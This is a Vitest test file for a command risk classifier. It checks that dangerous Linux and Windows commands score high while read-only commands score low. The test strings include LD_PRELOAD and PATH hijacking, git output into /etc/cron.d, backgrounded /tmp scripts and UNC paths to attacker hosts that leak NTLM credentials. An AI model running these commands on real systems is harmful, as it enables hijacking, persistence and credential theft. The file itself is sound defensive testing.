import { beforeEach, describe, expect, it, vi } from "vitest";

const mocks = vi.hoisted(() => ({
	statBackingObject: vi.fn(),
	streamStorageFile: vi.fn(),
	assertUploadDiskReserve: vi.fn(async () => undefined),
	resolveOutboundAddresses: vi.fn(),
	itsmConnectionFindUnique: vi.fn(),
	itsmEventFindFirst: vi.fn(),
	itsmEventCreate: vi.fn(),
	itsmEventUpdate: vi.fn(),
	teamCount: vi.fn(async () => 0),
	shareLinkFindUnique: vi.fn(),
	userFindUnique: vi.fn(),
	fileEntryFindFirst: vi.fn(async () => null),
	userStorageAccessCount: vi.fn(async () => 0),
}));

vi.mock("@/lib/storage/fs-backend", () => ({
	statBackingObject: mocks.statBackingObject,
}));
vi.mock("@/lib/security/outbound-dns", () => ({
	resolveOutboundAddresses: mocks.resolveOutboundAddresses,
}));
vi.mock("@/lib/db", () => ({
	prisma: {
		itsmConnection: { findUnique: mocks.itsmConnectionFindUnique },
		itsmEvent: {
			findFirst: mocks.itsmEventFindFirst,
			create: mocks.itsmEventCreate,
			update: mocks.itsmEventUpdate,
		},
		team: { count: mocks.teamCount },
		shareLink: { findUnique: mocks.shareLinkFindUnique },
		user: { findUnique: mocks.userFindUnique },
		fileEntry: { findFirst: mocks.fileEntryFindFirst },
		userStorageAccess: { count: mocks.userStorageAccessCount },
		$transaction: vi.fn(async (fn: (tx: unknown) => Promise<unknown>) =>
			fn({
				shareLink: { findUnique: mocks.shareLinkFindUnique },
				itsmEvent: { findFirst: mocks.itsmEventFindFirst, update: mocks.itsmEventUpdate },
				$queryRaw: vi.fn(async () => [{ id: "evt_1" }]),
			}),
		),
	},
}));
vi.mock("@/lib/crypto/service", () => ({
	isEncrypted: () => false,
	decrypt: (v: string) => v,
	encrypt: (v: string) => v,
}));
vi.mock("@/lib/concurrency/advisory-lock", () => ({
	acquireAdvisoryLock: vi.fn(async () => async () => undefined),
}));
vi.mock("@/lib/ticket/service", () => ({
	createTicket: vi.fn(async () => ({ id: "tkt_1" })),
	addTicketComment: vi.fn(),
	updateTicketStatus: vi.fn(),
}));
vi.mock("@/lib/ticket/transaction", () => ({
	lockTicket: vi.fn(),
}));

import { classifyCommandRisk } from "@/lib/command/risk-classifier";
import { __clearDingTalkReplayCacheForTest } from "@/lib/itsm/service-inbound";

describe("Opus high whole-project audit fixes (Shards A, B & C)", () => {
	beforeEach(() => {
		vi.clearAllMocks();
		__clearDingTalkReplayCacheForTest();
		mocks.teamCount.mockResolvedValue(0);
		mocks.fileEntryFindFirst.mockResolvedValue(null);
		mocks.userStorageAccessCount.mockResolvedValue(0);
	});

	it("P1-A + P2-4: blocks bare &, process substitution, env hijacking, rg --pre, git write/hook flags, uniq overwrite, dmesg -w, ss -K, and Windows UNC/-Wait/-ComputerName", () => {
		const highLinux = [
			"uptime & bash /tmp/x.sh",
			"ps aux & ./run.sh",
			"ls & perl -we 'system(1)'",
			"cat <(bash /tmp/x.sh)",
			"LD_PRELOAD=/tmp/x.so cat /etc/hostname",
			"PATH=/tmp ls",
			"GIT_EXTERNAL_DIFF=/tmp/x.sh git diff",
			"rg --pre=bash x /tmp",
			"git log --output=/etc/cron.d/x",
			"git diff --no-index --output=/tmp/out a b",
			"git diff --ext-diff",
			"git show --textconv HEAD:foo",
			"git tag v9",
			"git branch newbranch",
			"uniq /tmp/a /var/www/html/index.html",
			"dmesg -w",
			"dmesg --follow",
			"ss -K dst 1.2.3.4",
		];
		for (const cmd of highLinux) {
			expect(["high", "critical"], `expected high+ for: ${cmd}`).toContain(classifyCommandRisk(cmd, "LINUX").level);
		}

		// Safe read-only commands stay low
		for (const safe of [
			"LC_ALL=C ls -la /var/log",
			"rg error /var/log/syslog",
			"uniq -c /var/log/syslog",
			"git branch -a",
			"git tag -l",
			"ss -tlnp",
			"cat /var/log/syslog 2>&1 | tail -n 10",
		]) {
			expect(classifyCommandRisk(safe, "LINUX").level, `expected low for: ${safe}`).toBe("low");
		}

		// Windows UNC paths (NTLM leak) and -Wait / -ComputerName must be high
		for (const winHigh of [
			"type \\\\attacker\\share\\x",
			"Get-ChildItem -Path \\\\evil\\s",
			"Get-Content C:\\logs\\app.log -Wait",
			"Get-Process -ComputerName target",
		]) {
			expect(["high", "critical"], `expected high+ for Windows: ${winHigh}`).toContain(
				classifyCommandRisk(winHigh, "WINDOWS").level,
			);
		}
	});
});
